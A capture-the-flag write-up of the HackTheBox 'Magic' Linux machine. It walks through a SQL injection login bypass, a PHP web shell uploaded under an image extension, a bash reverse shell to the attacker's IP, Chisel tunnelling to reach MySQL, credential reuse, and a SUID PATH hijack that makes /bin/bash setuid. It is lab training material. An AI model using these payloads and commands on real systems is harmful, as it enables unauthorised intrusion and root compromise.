---
description: >-
  Magic HackTheBox Medium Linux machine writeup covering SQL injection,
  unrestricted file upload, Chisel tunnelling, MySQL credential recovery, and
  SUID PATH hijacking.
icon: linux
---

# Magic HackTheBox Writeup

{% embed url="https://app.hackthebox.com/machines/Magic" %}

{% hint style="warning" %}
**Skills:**

* Network and web enumeration
* SQL injection authentication bypass
* PHP upload filter bypass and remote command execution
* Chisel reverse port forwarding
* MySQL credential recovery and password reuse
* SUID `PATH` hijacking
{% endhint %}

## Reconnaissance

Create folders for scan results, collected content, scripts, and exploits:

```bash
mkdir -p {nmap,content,scripts,exploits}
```

Confirm the target is reachable:

```bash
nmap -sn 10.129.6.103
```

### Port scanning

Run a full TCP scan and save the results:

```bash
sudo nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.6.103 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1695).png" alt="Full TCP port scan results"><figcaption></figcaption></figure>

Ports `22` and `80` are open. Identify their services and versions:

```bash
nmap -sCV -p22,80 10.129.6.103 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1697).png" alt="Nmap service scan results"><figcaption></figcaption></figure>

### Port 80

The web application provides a login form and an image-upload feature.

<figure><img src="../../../.gitbook/assets/image (1696).png" alt="Magic landing page"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1698).png" alt="Magic login form"><figcaption></figcaption></figure>

Enumerate directories and PHP files:

```bash
gobuster dir -w `fzf-wordlists` -u http://10.129.6.103/ -x php -t 100
```

The scan identifies `index.php`, `login.php`, `upload.php`, and `images`.

<figure><img src="../../../.gitbook/assets/image (1699).png" alt="Gobuster directory enumeration results"><figcaption></figcaption></figure>

## Initial access

### SQL injection

The login form is vulnerable to authentication bypass:

```
' or 1=1-- -
```

<figure><img src="../../../.gitbook/assets/image (1700).png" alt="Successful SQL injection authentication bypass"><figcaption></figcaption></figure>

The application redirects to the upload page.

<figure><img src="../../../.gitbook/assets/image (1701).png" alt="Image upload page"><figcaption></figcaption></figure>

### PHP upload bypass

A direct PHP upload is blocked by the extension filter.

<figure><img src="../../../.gitbook/assets/image (1702).png" alt="Blocked PHP upload"><figcaption></figcaption></figure>

Append an image extension to the PHP payload. The server still interprets it as PHP:

```
cat.php.jpg
```

```php
<?php system($_GET["cmd"]); ?>
```

<figure><img src="../../../.gitbook/assets/image (1703).png" alt="PHP payload uploaded with a JPG extension"><figcaption></figcaption></figure>

Verify command execution:

```
http://10.129.6.103/images/uploads/cat.php.jpg?cmd=id
```

<figure><img src="../../../.gitbook/assets/image (1704).png" alt="Remote command execution"><figcaption></figcaption></figure>

Start a listener:

```bash
nc -nvlp 443
```

Then run this payload through the command parameter:

```php
<?php system("bash -c 'bash -i >& /dev/tcp/10.10.15.2/443 0>&1'"); ?>
```

<figure><img src="../../../.gitbook/assets/image (1711).png" alt="Reverse shell as web user"><figcaption></figcaption></figure>

## Lateral movement

### Recover database credentials

The `/var/www/Magic/db.php5` file contains database credentials.

<figure><img src="../../../.gitbook/assets/image (1712).png" alt="Database configuration file"><figcaption></figcaption></figure>

```
Username: theseus
Password: iamkingtheseus
```

<figure><img src="../../../.gitbook/assets/image (1713).png" alt="Database credentials"><figcaption></figcaption></figure>

List users with interactive shells:

```bash
cat /etc/passwd | grep /bin/bash
```

<figure><img src="../../../.gitbook/assets/image (1714).png" alt="Users with Bash shells"><figcaption></figcaption></figure>

MySQL only listens on loopback:

```bash
mysql -u theseus -p -h 127.0.0.1 -P 3306 Magic
```

### Forward MySQL with Chisel

{% embed url="https://github.com/jpillora/chisel" %}

Build a static Linux Chisel binary:

```bash
git clone https://github.com/jpillora/chisel
cd chisel
env GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -ldflags "-s -w" -o chisel_static .
```

Host the binary, then download it on the target:

```bash
python3 -m http.server 8081
wget http://10.10.15.2:8081/chisel_static
```

<figure><img src="../../../.gitbook/assets/image (1715).png" alt="Chisel binary downloaded on target"><figcaption></figcaption></figure>

Start the reverse server locally:

```bash
./chisel server -p 1234 -reverse
```

Connect from the target and forward MySQL:

```bash
./chisel_static client 10.10.15.2:1234 R:12345:127.0.0.1:3306
```

<figure><img src="../../../.gitbook/assets/image (1727).png" alt="Chisel reverse port forwarding connection"><figcaption></figcaption></figure>

Connect through the forwarded port:

```bash
mysql -u theseus -piamkingtheseus -h 127.0.0.1 -P 12345 Magic
```

<figure><img src="../../../.gitbook/assets/image (1728).png" alt="MySQL connection through Chisel tunnel"><figcaption></figcaption></figure>

Query the `login` table:

```sql
SELECT * FROM login;
```

<figure><img src="../../../.gitbook/assets/image (1732).png" alt="Credentials recovered from login table"><figcaption></figcaption></figure>

The table reveals `Th3s3usW4sK1ng`. Reuse it for the local `theseus` account:

```bash
su theseus
```

<figure><img src="../../../.gitbook/assets/image (1733).png" alt="Shell as theseus"><figcaption></figcaption></figure>

### User flag

<figure><img src="../../../.gitbook/assets/image (1734).png" alt="User flag"><figcaption></figcaption></figure>

## Privilege escalation

### Identify the vulnerable SUID binary

Enumerate SUID binaries:

```bash
find / -perm -4000 -type f 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (1735).png" alt="SUID binary enumeration"><figcaption></figcaption></figure>

`/bin/sysinfo` runs with root privileges.

<figure><img src="../../../.gitbook/assets/image (1736).png" alt="Sysinfo SUID binary"><figcaption></figcaption></figure>

Inspect its strings:

```bash
strings /bin/sysinfo
```

<figure><img src="../../../.gitbook/assets/image (1737).png" alt="Sysinfo binary strings"><figcaption></figcaption></figure>

The binary runs `cat /proc/cpuinfo` without an absolute path.

### Hijack the `cat` command

Create a malicious `cat` executable in `/tmp`:

```bash
cat > /tmp/cat <<'EOF'
#!/bin/bash
chmod 4777 /bin/bash
EOF
chmod +x /tmp/cat
```

<figure><img src="../../../.gitbook/assets/image (1738).png" alt="Malicious cat executable"><figcaption></figcaption></figure>

The script sets the SUID bit on `/bin/bash`.

Place `/tmp` first in `PATH`:

```bash
export PATH=/tmp:$PATH
```

<figure><img src="../../../.gitbook/assets/image (1740).png" alt="Modified PATH variable"><figcaption></figcaption></figure>

Run `sysinfo`. Its call to `cat` resolves to `/tmp/cat`:

```bash
/bin/sysinfo
```

<figure><img src="../../../.gitbook/assets/image (1739).png" alt="SUID binary execution"><figcaption></figcaption></figure>

Start Bash while preserving the elevated effective UID:

```bash
/bin/bash -p
```

<figure><img src="../../../.gitbook/assets/image (1741).png" alt="Root shell"><figcaption></figcaption></figure>

Verify root access:

```bash
/bin/cat /root/root.txt
```

<figure><img src="../../../.gitbook/assets/image (1742).png" alt="Root flag"><figcaption></figcaption></figure>
